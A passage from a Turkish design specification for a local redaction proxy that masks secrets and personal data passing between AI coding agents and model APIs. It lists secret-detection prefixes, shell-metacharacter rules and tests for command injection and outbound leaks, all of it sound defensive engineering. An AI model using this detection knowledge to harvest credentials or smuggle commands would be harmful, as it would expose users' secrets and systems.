| PII (`EMAIL PHONE IBAN CARD NATID`), `TERM` | R | R | inert → R; değil → **B** | R | inert → R; değil → **B** |
| `SECRET` | R | R | inert **ve** izin istemi açık → R; aksi → **B** | **B** | **B** |

- **R** = restore, **B** = block (§3.14). "Placeholder kalsın" hücresi yok. Bir block'ta tek hücre B ise tüm çağrı B.
- **inert** (vault girişinde bir kez hesaplanan bit): değer yalnız `[A-Za-z0-9_.@:/+=,%-]`, boşluk ve non-ASCII harf içerir, **ilk byte'ı `-` değildir ve tipi `SECRET` ise boşluk içermez** (`` $ ` \ " ' ; | & < > ( ) { } `` ve satır sonu yok). `UNKNOWN` adlı tool shell olabilir (`execute_command`), bu yüzden PII orada da inert şartına bağlıdır (r10-sec D3; ölçüm yok, güvenlik kuralı).
- **İzin istemi kapalı sayılır:** launcher argv'sinde `--dangerously-skip-permissions` / `--yolo` / `--full-auto`; `serve` modu (argv yok); `--strict`.
- `--strict` ek olarak: assistant metninde `http(s)://` veya `//` ile başlayan token içindeki `SECRET` restore edilmez; reasoning'de geç tespit → 400.
- Text-protokollü ajanlarda (Aider SEARCH/REPLACE, Cline XML) her şey TEXT sink'idir: tablo uygulanamaz (§10-6).

### 3.14 Zehirli tool adı ile block — tam tur
1. **Yanıt:** tutulan event'ler **restore edilmeden** (upstream byte'ları) bırakılır; yalnız ad alanına `__REDACTION_BLOCKED` eklenir. Alan: Anthropic `content_block.name`; Responses `name` (+ `response.completed.output[]`); Chat `function.name`. Event sayısı/sırası değişmez.
2. **Client:** bilinmeyen tool'u çalıştırmaz, `is_error:true` ile `<tool_use_error>Error: No such tool available: <ad>__REDACTION_BLOCKED</tool_use_error>` döner, döngü sürer. **Claude Code 2.1.332'de doğrulandı:** default izin modu ve `dontAsk` + `--allowedTools Bash`; argüman çok sayıda küçük `input_json_delta` ile gelse de aynı; işaret dosyası oluşmadı (ölçüldü, Claude Code 2.1.332, experiments/client/SONUC.md S1, S2c, S3, S4). **İzin-bypass modu ölçülemedi** (CLI root altında reddetti) ve diğer ajanlar test edilmedi: ikisi de [U] (§10-1).
3. **Sonraki her request:** adı `__REDACTION_BLOCKED` ile biten `tool_use`/`function_call`'da son ek sökülür (upstream kendi byte'larını görür); eşleşen `tool_result` / `function_call_output` / `role:"tool"` içeriği **tamamen** sabit cümleyle değiştirilir (ilk text leaf'i cümle, kalanlar boş) — client'ın hata metni son eki de içerdiği için yalnız ad alanını sökmek yetmez:
   `[redaction-proxy] Not executed: this call contained a masked value that is not substituted into this tool (a secret into shell/network/MCP/unknown tools, or a value that is unsafe inside a shell command). Reference it indirectly (environment variable, file path, command substitution) or use a file tool.`
   Cümle id içermez [A] → request'in saf fonksiyonu, restart'ta da aynı byte; journal yok.
4. Fixture'ı geçemeyen client'ta yedek: placeholder kalır + aynı not (dosyaya placeholder yazılma riski README'de). Modelin kendisinin yazdığı `…__REDACTION_BLOCKED` adı: çökme yok, en fazla prefix kırılması.

### 3.15 Reasoning zero-touch
| Dialect | Kanal | Aşağı (client'a) | Yukarı (upstream'e) |
|---|---|---|---|
| Anthropic | `thinking`/`redacted_thinking` block'ları, `thinking_delta`, `signature_delta` | 0 dokunuş, hold-back yok | 0 dokunuş + salt-okunur vault taraması |
| Responses | `reasoning` item (`summary`, `encrypted_content`), `response.reasoning_summary_text.delta/.done` | aynı | aynı |
| Chat | `reasoning_content` | restore yok | varsa salt-okunur tarama |
| Gemini (M5) | `thought:true` part, `thoughtSignature` | restore yok (`functionCall.args` restore edilir) | signature↔args bağı [U] |
Kullanıcı kendi ekranındaki thinking'de de placeholder görür; "yalnız ekranda restore" yoktur. Salt-okunur taramada hit (oturum proxy'siz başlamış ya da değer geç tespit edilmiş) → `LATE-DETECT` sayacı + çıkışta "rotate et" satırı; block yok (provider o metni zaten üretti). Şifreli alanlar taranamaz: belgelenmiş artık risk. *Karşı oy (proto r03): block'u düşür / 400.*

### 3.16 Fail-closed ve hata eşleme
| Durum | Yanıt (upstream'e 0 gövde byte'ı) |
|---|---|
| Bozuk/kesik JSON, derinlik > 128, yinelenen tanınan key, geçersiz escape, id çakışması, validator iş bütçesi aşımı, `serve` vault cap'i | dialect'in kendi error zarfı + **400** + `x-should-retry: false` (5xx değil: SDK'lar 5xx'i retry eder) |
| Gövdeli, tanınmayan endpoint (`/v1/files`, batches, embeddings, audio, realtime) | native 400, mesajda path |
| Gövdesiz GET/HEAD, bilinen prefix altında (`/v1/models`; Claude Code'un her açılışta yaptığı `HEAD /api/hello`) | buffer'sız passthrough |
| Gövde > 64 MB | okumadan 413 |
| Bilinmeyen `Content-Encoding`; decompress bombası | 415; ret |
| `Upgrade: websocket` | 426 |
| Token yok/yanlış; prefix'siz path | 404 (vault'a erişim yok) |
| Yanlış `Host`; `Origin` veya `Sec-Fetch-*` taşıyan istek | 403 |
| Upstream 401/429/529 | gövde + `retry-after` byte-identical relay; 30x takip edilmez |
| Panic | `panic=abort` → process ölür |
`count_tokens` aynı redaction'dan geçer. "Şeffaf passthrough" modu yoktur. Gate'i yeşil olmayan dialect binary'de route olarak bulunmaz.

## 4. Entity kataloğu
7 pack derli ve **her zaman açık**; locale seçimi, tip kapatma anahtarı yok. "ctx" = §3.6 şart. Rastgele geçiş oranları: (ölçüldü, Python referansı, experiments/SONUC.md D1). Etiket yalnız tespit oranı iddiasını ayırır; beş invariant iki sınıfta da geçerlidir.

| Entity (tip) | Locale | Validator | Context | Default | Etiket |
|---|---|---|---|---|---|
| Prefix secret, ~45 kural (`sk-ant-`, `sk-proj-`, `ghp_/gho_/ghu_/ghs_/ghr_`, `github_pat_`, `AKIA/ASIA…`, `xox?-`, `AIza`, `glpat-`, `npm_`, `hf_`, `sk_live_/rk_live_/sk_test_`, webhook URL'leri…; research/02 §3) (SECRET) | generic | prefix + charset run + uzunluk (§3.5) | yok | mask | kararlı (13 kuralda ölçüldü: her biri %100, n=602–670; kalanı ölçülmedi) |
| PEM private key (SECRET) | generic | `-----BEGIN…PRIVATE KEY-----` … `-----END` | yok | mask | kararlı |
| JWT (SECRET) | generic | `eyJ` + header base64url decode'unda `"alg"` | yok | mask | kararlı |
| DB-URL parolası (SECRET) | generic | `scheme://user:password@host`; yalnız parola span'i; şablon/`changeme` reddi | yok | mask | kararlı |
| `Bearer `/`Basic ` + run ≥ 20; base64 literal formları (SECRET) | generic | charset run; b64 decode + iç validator | yok | mask | deneysel |
| Keyword-assignment (SECRET) | generic | §3.8 | key adı | mask | deneysel |
| Email (EMAIL) | generic | pragmatik biçim + TLD; allowlist §3.5 | yok | mask | kararlı |
| Kart (CARD) | generic | 13–19 hane, Luhn + BIN prefix + uzunluk (16 hanede %2.90); test kartları muaf | yok | mask | kararlı |
| IBAN (IBAN) | generic (~80 ülke) | ülke uzunluk tablosu + mod-97 (%1.04) | yok | mask | kararlı |
| Telefon `+CC` (PHONE) | generic | `+` + 7–15 hane, 7 ülke için ulusal desen | yok | mask | deneysel |
| TCKN (NATID) | TR | 11 hane, `d1≠0`, çift checksum (rastgele geçiş %0.91) | yok | mask | kararlı |
| VKN (NATID) | TR | 10 hane, mod algoritması (rastgele geçiş %9.98) | `vkn`, `vergi no`, `vergi kimlik` | mask | deneysel |
| Steuer-ID (NATID) | DE | ISO 7064 MOD 11,10 + tekrar kuralı (%0.30) | yok | mask | kararlı |
| DNI / NIE (NATID) | ES | mod 23 harfi (DNI %3.85, NIE %3.89) | yok | mask | kararlı |
| SSN (NATID) | EN/US | tireli + area/group/serial kuralları, checksum yok | `ssn`, `social security` | mask | deneysel |
| My Number (NATID) | JA | 12 hane, mod 11 (%9.92) | `マイナンバー`, `個人番号`, `my number` | mask | deneysel |
| RRN (NATID) | KO | tireli + geçerli YYMMDD + G∈1–8; checksum aranmaz | `주민등록번호`, `주민번호`, `RRN` (her zaman) | mask | deneysel |
| GSTIN (NATID) | HI/IN | 15 char, base-36 checksum, `Z` konumu (%0.07) | yok | mask | kararlı |
| Aadhaar (NATID) | HI/IN | 12 hane, Verhoeff + `d1∈2–9` (%8.07) | `aadhaar`, `aadhar`, `आधार`, `uid` | mask | deneysel |
| PAN (NATID) | HI/IN | `[A-Z]{3}[ABCFGHJLPT][A-Z]\d{4}[A-Z]`, checksum yok (biçim %38.5) | `pan`, `पैन` | mask | deneysel |
| Ulusal mobil (PHONE) | TR `05xx`; US `(NXX) NXX-XXXX`; ES `[67]\d{8}`; JA `0[789]0-…`; KO `01x-…`; IN `[6-9]\d{9}` | desen önce, context sonra | `tel telefon cep gsm` / `phone tel cell` / … | **v0.1'de OFF** | — |
| `terms.txt` / `--mask` literal'i (TERM) | hepsi | literal + ≤ 8 varyant (§8) | yok | mask | deneysel (varyant recall'u 621/621 ölçüldü) |
| PERSON, ADDRESS | hepsi | NLP sidecar (§5) | — | v0.1'de **yok** | — |

**OFF (kod yok):** DOB ve çıplak tarih, IPv4/6, MAC, UUID, hash, posta kodu, plaka, sabit hat, ETH/BTC, home-path kullanıcı adı, bağlamsız entropy, MRZ, Personalausweis, IMEI, CIF, ORG, çıplak 9/10/13 hane. *Karşı oy (advocate r09): MRZ/Personalausweis gate'i geçerse deneysel kalsın.*
**Ulusal mobil neden OFF:** context'li recall %100 (6 ülke, 2561/2561) ama context kelimesi taşıyan rastgele 9–11 haneli sayı satırlarının %21.9'u maskelendi: 93.1 FP / 100 KB (IN 58.4, ES 28.7, KR 3.6, TR 1.9, JP 0.5; kapı ≤ 0.1). H1 korpusu context kelimesi içermediği için kapıyı boş geçiyordu (ölçüldü, Python referansı, experiments/SONUC.md D13). Geri dönüş: desen sıkılaştırılıp aynı stres korpusunda ülke başına ≤ 0.1 ölçülürse.
Dürüst sonuç (README'ye): **JA ve KO'da locale'e özgü "kararlı" entity yoktur.** Context kelime listeleri [M]; ana dil konuşuru gözden geçirene dek "tetikleyiciler doğrulanmadı" notu taşır (TR listesini owner onaylar).

## 5. NLP katmanı — ilk spike NO-GO (maliyet); ikinci spike sürüyor, karar bekliyor

v0.1.0'da ürün kodu yok. **Durum:** ilk spike tamamlandı, sonucu aşağıda. Owner bunun üzerine kalite hedefini locale başına **precision ≥ 0.90 ve recall ≥ 0.90** olarak yükseltti; ikinci spike (`experiments/nlp/v2/`) bu hedefle sürüyor ve bitmedi. Bu bölüm o sonucu önceden yargılamaz; maliyet sınırları (aşağıdaki tablo) owner'ın "donanımı yormasın, disk yemesin" şartının ölçüsüdür ve ikinci spike de onlarla değerlendirilir.

**Tasarım (değişmedi).** Ayrı process `kakure-ner`, core'un child'ı, core'a asla link edilmez; yalnız stdio pipe, socket yok. int8 ONNX token classifier, yalnız `PERSON` + `ADDRESS`; model yalnız span **ekler**, deterministik katman model kuruluyken ve değilken bit-bit aynıdır. Girdi: yeni user prose + prefilter'dan geçen `tool_result` pencereleri (*karşı oy advocate r03*); assistant/`system`/`tools[]`/reasoning asla. Kabul eşiği ortalama token olasılığı PERSON ≥ 0.90, ADDRESS ≥ 0.85; ≥ 2 token veya ≥ 5 harfli PERSON vault'a girer. Sonuç `keyed_hash(pencere)[16 B] → span listesi` RAM cache'inde dondurulur (cap 8 MB). Lazy spawn; **90 s** iş yoksa kendi çıkar. ≤ 2 thread, `allow_spinning=0`, GPU yok. Kurulum yalnız açık komutla (`names on`); sidecar + runtime + model + tokenizer SHA-256'ları core'da gömülü; Linux'ta seccomp; çıktı core'da doğrulanır. Açıkken sidecar ölürse 1 respawn, sonra 400; "yavaşsa atla" yasak.

| Kalem | Sınır (no-go) | İlk spike: `privaite-pii-minilm` int8, 2 thread (ölçüldü, experiments/nlp/SONUC.md) |
|---|---|---|
| Model + tokenizer dosyası | ≤ 60 MB (> 120 MB) | 118.1 + 17.1 = 135.2 MB — tokenizer önceki bütçede hiç sayılmamıştı |
| Sidecar + runtime | ≤ 25 MB (> 40 MB) | ORT kütüphanesi 36.6 MB + tokenizers 11.6 MB; Rust sidecar ölçülmedi |
| RSS yüklü / boşta | ≤ 250 MB / 0 (> 300 MB) | **489 MB** yüklü, 533 tepe (Python harness; 79 MB'ı yorumlayıcı) |
| Hız | ≤ 40 ms / 1K char (> 80) | **801–876 ms / 1K char**; gözlenen en iyi tek koşu 267 ms; yüklü makine, gürültü ≥ 2× |
| Soğuk yükleme | ≤ 800 ms | **7190 ms** |
| Tipik tur | p50 ≤ 150 ms (> 300) | 500 char mesajda p50 261, p95 486 ms |
| Enerji | ≤ 30 CPU-sn / saat | ≈ 1.1 CPU-sn / 1K char → ~27K char'da dolar (türetilmiş) |
| PERSON precision / recall | owner hedefi ≥ 0.90 / ≥ 0.90 (ilk spike eşiği P ≥ 0.90, TR R ≥ 0.70) | P 0.90–0.95 (TR 0.90, sınırda); **R 0.66–0.78** (TR 0.71, JA 0.66, KO 0.67); F1 0.77–0.85 |
| ADDRESS precision | ≥ 0.85 | Latin 0.95–0.99, KO 0.97, HI 0.99, **JA 0.53**; adresin ~%40'ı (şehir/posta kodu) açıkta kalır |
| Kod satırlarında span | 0 | **11 span** / 300 lockfile-minified-UUID satırı |
| Prefilter eleme/geçiş oranı | ≥ %90 / ≥ %95 | (hedef, ölçülmedi) |
İlk spike'ın diğer adayları: `kiji` (66 MB) eşikli modda her locale'de 0 span; `scnsoft` lisansı üretime izin vermiyor ve L6 olduğu hâlde en iyi koşuda 104 ms/1K; `Tamarillo` 437 MB, 928 MB RSS (kalite tavanı olarak ölçüldü: F1 0.86–0.90). Bütçe içinde kalan tek yöntem (tetikleyici + hitap kuralları): precision 1.00, recall 0.09–0.28. Eval seti sentetiktir ve ana dil konuşuru görmedi; kalite satırları zayıf kanıttır. İlk spike'ın "C2/C3'e başlanmasın" önerisi alınmadı: ikinci spike'ı önceden yargılar.

**Karar kuralı (ikinci spike bitince uygulanır).** Kalite hedefi **ve** maliyet sınırları birlikte tutarsa `names on` v0.2'ye girer. Tutmazsa `names` komutu ve sidecar yazılmaz, isim koruması `terms.txt` ile kalır, README "isim modeli yok, neden: tablo" yazar. Hangi şartın gevşetileceğine (kalite mi, maliyet mi) owner karar verir (§10-2).

## 6. Stack kilidi, sertleştirme, DoS sınırları

**Core crate'leri:** `tokio` (rt, net, io-util, process, time; current-thread, `macros` yok) · `hyper` 1.x (http1, server, client) · `hyper-util` · `http-body-util` · `bytes` · `rustls` (ring, tls12+13, default-features off) · `tokio-rustls` · `webpki-roots` · `ring` (hmac, rand, constant_time — başka kripto crate'i yok) · `aho-corasick` · `memchr` · `ruzstd` (decode-only) · `flate2` (`rust_backend`, yalnız gzip decode) · `zeroize` · `libc` (yalnız `sys`). *Karşı oy (sec r07): `flate2` yerine doğrudan `miniz_oxide`.*
**Yasak (`cargo deny` bans):** `regex*`, `serde`, `serde_json`, `toml`, `clap`, `h2`, `openssl`/`native-tls`, `tracing`/`log`, `reqwest`, `axum`/`tower`, `chrono`, `anyhow`, `phf`, tokio `rt-multi-thread`, `ring` dışı `*-sys`, ağa çıkan `build.rs`, git dependency, UPX. `regex` ve `serde_json` yalnız dev-dependency (fuzz oracle).
**Bağımlılık gate'i:** direct ≤ **15** (yukarıdaki listenin tamamı; önceki "≤ 14" listeyle çelişiyordu), `Cargo.lock` ≤ 70. İskelette 11 direct / 50 toplam, yasak crate eşleşmesi yok; `ruzstd`, `flate2`, `zeroize`, `libc` henüz linkli değil → alt sınır (ölçüldü, Rust iskeleti, spike/SONUC.md); yeni crate = aynı PR'da `deps.allow` güncellemesi.
**TLS:** gömülü Mozilla kökleri; process env'inde `NODE_EXTRA_CA_CERTS` / `SSL_CERT_FILE` varsa **eklenir** (parite: ajan neye güveniyorsa); başlangıçta `ek CA: <yol>` satırı. Upstream h1-only, pool host başına ≤ 8 idle, idle 60 s.
**Upstream:** path'in fonksiyonu, derli tablo — `/v1/messages*` ve `HEAD /api/hello` → `api.anthropic.com`; `/v1/responses`, `/v1/chat/completions`, `/v1/models` → `api.openai.com` (`ChatGPT-Account-ID` taşıyan istek → `chatgpt.com/backend-api/codex` [C]). Launcher'ın process env'indeki `ANTHROPIC_BASE_URL` / `OPENAI_BASE_URL` upstream olarak kabul edilir: yalnız `https` veya loopback, project dosyası okunmaz, child başlamadan `upstream: <host> (env)` satırı. *Karşı oy (detect r09): yalnız argv bayrağı.*
**Kod kuralları:** `#![forbid(unsafe_code)]` (tek istisna `sys`); `overflow-checks = true` release'te; `panic = "abort"`; vault/key tiplerinde `Debug`/`Display` yok; panic hook yalnız dosya:satır; log altyapısı yok; gövde hiçbir seviyede yazılmaz; hot path allocation'sız; allocator sistem.
**Listener:** yalnız `127.0.0.1`, ephemeral port; base URL `http://127.0.0.1:PORT/<128-bit base62 token>`, ilk path segmenti constant-time; exact `Host: 127.0.0.1:PORT`; `Origin`/`Sec-Fetch-*` → 403; CORS/`OPTIONS` yanıtı yok; control/report endpoint'i sıfır. Path'li base URL kabul etmeyen client (Goose host-only [C]) listeden çıkar; token'sız mod yok.
**Process:** startup'ta `RLIMIT_CORE=0`, Linux `prctl(PR_SET_DUMPABLE,0)`, macOS `PT_DENY_ATTACH`; vault ve `k` `Zeroizing`; `mlock` yok ve iddiası da yok. Child çalışırken tty'ye **0 byte**.
**DoS sınırları (sayaç; timer yalnız istek ortasında):** gövde ≤ 64 MB · decompress çıktısı ≤ 64 MB ve ilk 1 MB'tan sonra oran > 100× → kes · JSON derinliği ≤ 128 · header ≤ 64 KB · SSE event ≤ 16 MB · tool-arg buffer ≤ 256 KB · bağlantı ≤ 64 (dolunca en eski idle kapanır) · header okuma 10 s, body boşluğu 60 s · validator işi ≤ 8 × gövde · `terms.txt` ≤ 512 satır × 8 varyant · vault automaton'u ≤ 256 değer · `LOCAL` tool-arg tamponu ≤ 16 MB · `serve` vault ≤ 65 536.
**Build/release:** lisans Apache-2.0; `lto="fat"`, `codegen-units=1`, `strip="symbols"`; `opt-level` s/3 seçimi M1 ölçümüyle; target'lar `x86_64`/`aarch64-unknown-linux-musl` + `aarch64`/`x86_64-apple-darwin`; Windows için yalnız bloklamayan `cargo check` (*karşı oy proto/detect r09: build + boyut job'ı ilk günden*). `rust-toolchain.toml` pinli, `--locked`, action'lar commit SHA ile pinli, `cargo deny` + `cargo audit`. Release = GitHub Release: binary + `SHA256SUMS` + build attestation + CycloneDX SBOM; kurulum sürüm pinli `install.sh` (indirir, hash doğrular). Reproducibility iddiası yalnız linux-musl'da ve çift-derleme diff = 0 gate'i yeşilse.

## 7. Bütçeler ve release gate'leri (aşım = exit 2)
Performans sütunu `spike/SONUC.md`'den: Rust **ölçüm iskeleti** (ürün değil; gövde tek leaf, walker/decode/context yok; 4 çekirdek crate linkli değil; TLS linkli ama el sıkışma koşmadı). Paylaşımlı makine, load average 15–25: **boyutlar kesin, gecikmeler üst sınır**; boyut ve crate sayısı alt sınır. Gate'ler M1'de ürünle, sessiz makinede yeniden ölçülür (sıkılaştırma serbest; gevşetme görünür commit ister). README rakamları CI çıktısından üretilir.

| Metrik | Gate | Ölçülen (Rust iskeleti, spike/SONUC.md) | Karar |
|---|---|---|---|
| Binary, stripped | ≤ 5.0 MB | 2.43 MB (glibc), 2.55 MB (musl), TLS'li, opt 3; opt-z 1.91 MB | korunur; tam bağımlılıkla M1'de yeniden. `opt-level` seçimi: boyut farkı kesin (%21), hız farkı gürültüde → sessiz makinede |
| RSS: açılış / ilk request sonrası idle / 2 MB gövde tepesi | ≤ 6 / ≤ 10 / ≤ 20 MiB | 3.3 / 3.4 / 7.5 MiB | korunur |
| RSS, 100 × 2 MB sonrası | **HWM ≤ 16 MiB** (eski: idle ≤ 14) | HWM 11.9–12.7 MiB; idle 4.5, bir koşuda 12.3 (allocator bırakmadı) | yeniden tanımlandı |
| Idle, 60 s | 0 wakeup, 0 ms CPU | 30 s'de 0 tick, 0 context switch, 1 thread — **timer'sız** iskelette | korunur; ürün pool-idle ve istek-içi timer ekler, ürün için (hedef, ölçülmedi) |
| **Maske + restore oranı** (PR gate): p50(proxy) / p50(maskesiz passthrough proxy) | 200 KB ≤ 1.75 · 2 MB ≤ 2.25 | 1.53 · 2.02 (fark: +1.8 ms · +24.3 ms; p99 +5.4 · +48.0) | **yeni**; mutlak ms yerine oran, runner'dan bağımsız |
| Toplam eklenen gecikme p50 / p99 (proxy − doğrudan; sıcak bağlantı; gecelik, pinli makine) | 10 KB ≤ 0.4 / 1 ms · 200 KB ≤ 4 / 14 ms · 2 MB ≤ 40 / 85 ms | 0.29 / 0.81 · 3.4 / 13.7 · 38.8 / 83.9 ms | **gevşetildi**; eski 0.2/1 · 2/5 · 22/35 tutmadı |
| TTFT eki, 10 KB | p50 ≤ 0.4 ms, p99 ≤ 1 ms | 0.26 / 0.81 ms | gevşetildi (eski p50 ≤ 0.1). `[` içermeyen event ≤ 2 µs: (hedef, ölçülmedi) |
| Tarama, kod-benzeri isabetsiz girdi (tam pipeline) | ≤ 0.85 ms / 100 KB (≈ 118 MB/s) | 0.66 ms (154.8 MB/s; 2 MB'ta 150.4, koşu min. 100) — walker'sız, iyimser | korunur; ayrı "boş vault ≥ 150 MB/s" satırı silindi (tek sayı) |
| Tarama, isabet-yoğun girdi | ≤ 2.5 ms / 100 KB | 2.34 ms (43.7 MB/s) | **yeni satır**; aday geçişi 0.77, kalanı isabet başına iş |
| Vault automaton'u dolu ve hazırken tarama | ≥ 110 MB/s | 165.7 MB/s (1024 değer) | korunur; cap'teki automaton ile ölçülür |
| Vault automaton kurulumu | ≤ 5 ms @ 256 değer | 16.3 ms @ 1024 değer | 1024'te tutmadı → cap 256 + kimlikler sözlükte (§3.10); 256'da (hedef, ölçülmedi) |
| base64 atlama ≥ 1 GB/s · kötü durum ≤ 4 × temiz · `süre(2n) ≤ 2.3 × süre(n)` · `run` → child exec ≤ 10 ms · statik automaton ≤ 5 ms · detection verisi ≤ 40 KB | — | — | (hedef, ölçülmedi) |
| Regresyon | herhangi bir satırda > %10 kötüleşme; pack/kural başına > %5 tarama artışı | — | oran gate'i |

**Hangi sapma mimariden, hangisi düzeltilebilir.** *Mimari (kalıcı):* gövde tamamen tamponlanır (fail-closed ve `Content-Length` için) ve araya ikinci bir hop girer; hiçbir şey maskelemeyen proxy bile 200 KB'ta +1.9 ms, 2 MB'ta +17.0 ms ekledi (p99 +5.5 / +38.4). 2 MB'ı ~150 MB/s ile taramak tek başına ≈ 14 ms'dir. Eski 2 MB p50 ≤ 22 ms bütçesi bu yüzden hiçbir zaman gerçekçi değildi. *Düzeltilebilir:* vault automaton'unun her yeni değerde baştan kurulması (§3.10 ile giderildi); isabet başına `HashMap` + HMAC + tahsis maliyeti (isabet-yoğun girdide 3.5× yavaşlama; değer başına HMAC cache'i ve arena ile M2'de); 100 × 2 MB sonrası allocator'ın belleği bırakmaması. Sahte upstream 2 MB'ı 512 çerçeveye böldüğü için büyük gövdede mimari pay şişkin olabilir.
**Kullanıcı ne hisseder (yüklü makinede ölçülen üst sınırlar):** 10 KB'lık istekte +0.3 ms; 200 KB'lık tipik ajan turunda +3–4 ms (en kötü ~14 ms); 2 MB'lık çok uzun bağlamda +~40 ms (en kötü ~85 ms) ve o an tek çekirdek ~40 ms meşgul. İlk token +0.3 ms gecikir. Saniyeler süren bir model çağrısında bunlar algılanmaz. Boştayken CPU 0, bellek ≈ 3.4 MiB; en yoğun anda < 13 MiB; diskte ≈ 2.5 MB. "Hissedilmez" ya da "sıfır overhead" yazılmaz; bu sayılar yazılır.

**Tespit gate'leri** (seed'den üretilen korpus; generator validator kodunu **paylaşmaz**; carrier şablonlarının %30'u hold-out ve gate yalnız hold-out'ta; elle etiket = 0 belge). **Sentetik regresyon gate'idir, doğruluk iddiası değildir:** referansta generator ile dedektör aynı spesifikasyondan yazıldı (çapraz doğrulama 16/16 tip %100). "Referans" sütunu = (ölçüldü, Python referansı, experiments/SONUC.md D5, D5', D12–D14); Rust ürünü için gate sütunu geçerlidir.
| Sınıf | Gate (recall) | Referans | Negatif gate'i |
|---|---|---|---|
| Prefix secret | kural başına ≥ %99.5; canary %100 | 13 kuralda her biri %100 (n=602–670; en düşük Wilson alt sınırı %99.37); kalan ~30 kural ölçülmedi | sahte-secret'ta 0 maske (referans: near-miss 0/520, kod korpusunda 0 isabet) |
| Strong-checksum + email | satır başına ≥ %99; her carrier × kodlama hücresinde ≥ %97 | %100 (n=15 783), gate altı hücre 0 | near-miss'lerin %100'ü reddedilir |
| Weak + context | tetikleyici pencerede ≥ %98 | %100 (n=1497) | tetikleyicisiz: 0 maske (VKN ve PAN 0/2000) |
| Keyword-assignment | anahtar adı değerden önce gelen span'lerde ≥ %95 (**gate**) | %99.45 (n=1451 hold-out); tümünde %99.67 (n=4528) | şablon/dolaylı değerlerde 0 maske; H1'de 0 (referans 0.000 / 100 KB) |
| Keyword-assignment, **tüm** etiketli secret'lar | gate değil; README'de aynı satırda yayınlanır | **%73.12** (n=6172) | — |
| Ulusal mobil (v0.1'de OFF) | geri dönüş şartı: context kelimeli rastgele-sayı korpusunda ülke başına ≤ 0.1 FP / 100 KB | recall %100; stres korpusunda 93.1 FP / 100 KB | H1 tek başına yetmez (context kelimesi içermez) |
| `terms.txt` | üretilen tüm varyantlarda %100 | 621/621 (200 terim, TR/DE/ES/JA/KO/HI; apostroflu ek dahil); apostrofsuz çekim bilinçli kaçak | alt-dizi tuzağında 0 maske (referans 0/18) |
- **H1 (kod/config negatifleri) — leaf tanımı:** aynı korpus iki bölünmeyle koşar: (A) her dosya tek leaf, (B) her satır ayrı leaf. Yoğunluk kuralı olmadığı için **A = B olmak zorundadır** (eşit değilse leaf'e bağlı gizli durum var demektir = fail). Gate'ler: (i) context'siz sayısal tipler dışındaki her sınıfta **0**; (ii) sayısal tiplerde aday başına yanlış maske oranı ≤ ölçülen rastgele geçiş + 0.2 puan (TCKN ≤ %1.1, Steuer-ID ≤ %0.5, kart ≤ %3.1, DNI/NIE ≤ %4.1); (iii) toplam ≤ **3.2 FP / 100 KB**. Referans: 4.88 MB kod korpusunda 135 isabet = 2.703 / 100 KB, %95 GA [2.25, 3.16] (TCKN 0.981, kart 1.381, Steuer-ID 0.340; diğer sınıflar 0) (ölçüldü, Python referansı, experiments/SONUC.md D4, D4'). Eski "≤ 0.5" kapısı ölçülmemiş bir hedefti; yalnız dosya = leaf ve yoğunluk kuralıyla tutuyordu. Lockfile / minified / UUID / hash katmanında tam 0 (hedef, ölçülmedi — sınır kuralları §3.5).
- **H2 (sayı-yoğun):** yalnız (ii) uygulanır; üstü validator hatasıdır. FP / 100 KB raporlanır, gate değildir.
- Escape eşitliği: ham ve `\uXXXX` belgede span kümesi birebir (referansta fark 0; `olc`'de de koşar). Önceki release'e göre herhangi bir hücrede > 0.5 puan recall düşüşü = fail.

**Protokol ve güvenlik gate'leri:** conformance C1–C12 (r08-proto §2) her dialect için; adversarial A–E (r08-sec §1): A evasion must-pass, B rehydration oracle/listener, C injection → block (gerçek shell fixture'ında işaret dosyası oluşmaz), D fail-closed, **E süreç sınırında outbound canary** (netns; tüm soket + dosya yazımlarında canary'nin ham / JSON-escaped / base64 / percent / hex biçimi 0; tek upstream host). Known-gap'ler xfail testi + README satırı; README listesi = xfail listesi.

| `make olc` (< 30 s, debug build, zamanlama gate'i yok) | `make qa` (tam, release build) |
|---|---|
| validator birim testleri (kural başına 1 pozitif + 1 negatif) | tam korpus (≈ 60 MB + H2 ≈ 20 MB; tahmin) ve entity × locale tablosu |
| split round-trip: ~20 küçük fixture, **her byte offset** | C1–C12 × dialect, L1 × L2 bölme, 30 turluk replay |
| canary: mock upstream'de 0 (düz, `\u`, gzip, split SSE, `tool_result`) + log grep 0 | adversarial A–E, 3 turluk thinking canary |
| byte-identical: span dışı her byte + reasoning hash eşit | fuzz, hedef başına 60 s: walker (`serde_json` oracle), SSE framer, restorer DFA, decompress |
| mini hard-negative (~200 KB): sayısal olmayan sınıflarda 0 maske; A = B; escape eşitliği | boyut, RSS, 60 s idle wakeup, gecikme **oranı** (passthrough'a göre), tarama hızı |
| property testleri (sınırlı vaka) + korpusun 1/20 örneklemi + 2 s fuzz dumanı | `cargo deny` + `deps.allow`; linux-musl çift-derleme sha |
| deterministik perf vekilleri: hot path allocation = 0, zero-copy sayacı = `[`'siz event sayısı, leaf başına geçiş sayısı sabit | pinli sürümde ajan smoke'u (sahte upstream'e karşı; bilinmeyen-tool fixture'ı dahil) |
`olc`'ye eklenen her test süresiyle birlikte gelir. Kapı betikleri `set -eo pipefail` ile başlar; karar çıkış kodundan türer.
**Gece (bloklamaz):** canlı API'de placeholder survival ≥ %99.5 (locale × tip; TR/KO ek hatası ayrı sütun), `prefix_mismatch_behavior:"error"` ile 0 adet 400, cache-read sapması ≤ %1, 5 `.env` görevi, ajan `latest` smoke'u, mutlak süreler pinli makinede. **Elle, release başına:** abonelik OAuth, Codex ChatGPT login, CredData / ai4privacy / REDACT → `eval/RESULTS.md` (kapsanan sınıfta dış recall < %80 → release durur veya README satırı düşer).

## 8. Kullanıcı yüzeyi

| Komut | Davranış |
|---|---|
| `kakure run -- <komut…>` | Ephemeral port + token; env yalnız child'a: `ANTHROPIC_BASE_URL`, `OPENAI_BASE_URL`, `OPENAI_API_BASE` (`…/v1`), `ANTHROPIC_API_BASE`, `CLAUDE_CODE_DISABLE_NONESSENTIAL_TRAFFIC=1`. `argv[0]` taban adı `codex` ise `-c` ekleri (`base_url`, `wire_api="responses"`, `requires_openai_auth=true`, `supports_websockets=false`) [U]; kullanıcının config dosyasına yazılmaz. Ajan tanıma başka yok. Child ile çıkar; çıkış kodu child'ınki. |
| `kakure serve [--port N]` | Ön planda; açılışta yapıştırılacak base URL'leri basar. Token her başlatmada yeni ve zorunlu (*karşı oy advocate r09: env ile sabitlenebilsin*). İzin atlanmış sayılır (§3.13). |
